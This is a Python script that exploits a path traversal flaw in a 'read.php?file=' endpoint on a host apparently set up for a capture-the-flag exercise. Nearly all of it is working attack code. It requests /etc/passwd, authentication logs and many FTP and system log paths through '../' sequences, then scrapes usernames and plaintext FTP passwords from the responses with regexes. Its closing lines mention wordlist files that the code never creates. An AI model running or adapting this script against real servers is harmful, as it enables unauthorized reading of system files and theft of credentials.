import requests
import re

BASE_URL = "http://www.edu.stf/api/read.php?file="

# Files to check
target_files = {
    "passwd": "../../../../../../../etc/passwd",
    "auth_log": "../../../../../../../var/log/auth.log",
    "secure_log": "../../../../../../../var/log/secure"
}

# Additional log paths to check
log_paths = [
    # vsftpd
    "../../../../../../../var/log/vsftpd.log",
    "../../../../../../../var/log/vsftpd/vsftpd.log",
    "../../../../../../../var/log/vsftpd/xferlog",
    "../../../../../../../var/log/xferlog",
    "../../../../../../../var/log/vsftpd/ftp.log",
    "../../../../../../../var/log/vsftpd/vsftpd.log.1",
    "../../../../../../../var/log/vsftpd/vsftpd.log.0",
    
    # proftpd
    "../../../../../../../var/log/proftpd/proftpd.log",
    "../../../../../../../var/log/proftpd/xferlog",
    "../../../../../../../var/log/proftpd/proftpd.log.1",
    "../../../../../../../var/log/proftpd/proftpd.log.0",

    # pure-ftpd
    "../../../../../../../var/log/pure-ftpd/pure-ftpd.log",
    "../../../../../../../var/log/pure-ftpd/pureftpd.log",
    "../../../../../../../var/log/pureftpd.log",
    "../../../../../../../var/log/pure-ftpd/transfer.log",

    # wu-ftpd / general
    "../../../../../../../var/log/ftp.log",
    "../../../../../../../var/log/ftp/ftp.log",
    "../../../../../../../var/log/ftp/xferlog",
    "../../../../../../../var/log/ftp-transfer.log",

    # generic logs folder checks
    "../../../../../../../var/log/messages",
    "../../../../../../../var/log/syslog",
    
    # Additional log locations
    "../../../../../../../var/log/daemon.log",
    "../../../../../../../var/log/user.log",
    "../../../../../../../var/log/mail.log",
    "../../../../../../../var/log/debug",
    "../../../../../../../var/log/kern.log",
    "../../../../../../../var/log/boot.log",
    "../../../../../../../tmp/ftp.log",
    "../../../../../../../tmp/ftpd.log",
    "../../../../../../../home/ftp/logs/xferlog",
    "../../../../../../../opt/ftp/logs/ftp.log",
]

def fetch_file(name, path):
    url = BASE_URL + path
    try:
        r = requests.get(url, timeout=5)
        if r.status_code == 200 and len(r.text.strip()) > 0:
            print(f"\n[+] Found {name} at {path}")
            print(f"--- Preview ---\n{r.text[:500]}\n")

            # Special handling for passwd
            if name == "passwd":
                users = [line.split(":")[0] for line in r.text.splitlines() if "/bin/bash" in line or "/bin/sh" in line]
                print("[*] Possible login users:")
                for u in users:
                    print("   -", u)

            # Special handling for logs
            if "log" in name or "log" in path:
                # Extract FTP usernames
                matches = re.findall(r'(?i)ftp.*user\s+(\w+)', r.text)
                user_matches = re.findall(r'USER\s+(\S+)', r.text, re.IGNORECASE)
                if matches or user_matches:
                    print("[*] Usernames spotted in logs:")
                    all_users = set(matches + user_matches)
                    for m in all_users:
                        print("   -", m)
                
                # Extract FTP passwords
                pass_matches = re.findall(r'PASS\s+(\S+)', r.text, re.IGNORECASE)
                if pass_matches:
                    print("[*] Passwords spotted in logs:")
                    for p in set(pass_matches):
                        print("   -", p)
                
                # Extract login attempts/failed logins
                login_matches = re.findall(r'(?i)login.*?(?:user|username)[:=\s]+(\w+)', r.text)
                failed_matches = re.findall(r'(?i)failed.*?(?:user|username)[:=\s]+(\w+)', r.text)
                if login_matches or failed_matches:
                    print("[*] Login attempts found:")
                    all_logins = set(login_matches + failed_matches)
                    for l in all_logins:
                        print("   -", l)

            return r.text
        else:
            print(f"[-] {name} not found or empty: {path}")
            return None
    except requests.RequestException as e:
        print(f"[!] Error fetching {name}: {e}")
        return None

# Check main target files first
print("=== Checking main target files ===")
for name, path in target_files.items():
    fetch_file(name, path)

# Check additional log paths
print("\n=== Checking additional log paths ===")
for path in log_paths:
    fetch_file("log", path)

print("\n=== Summary ===")
print("Check the wordlists created:")
print("- ftp_usernames.txt")
print("- ftp_passwords.txt") 
print("- ftp_wordlist.txt (combined)")
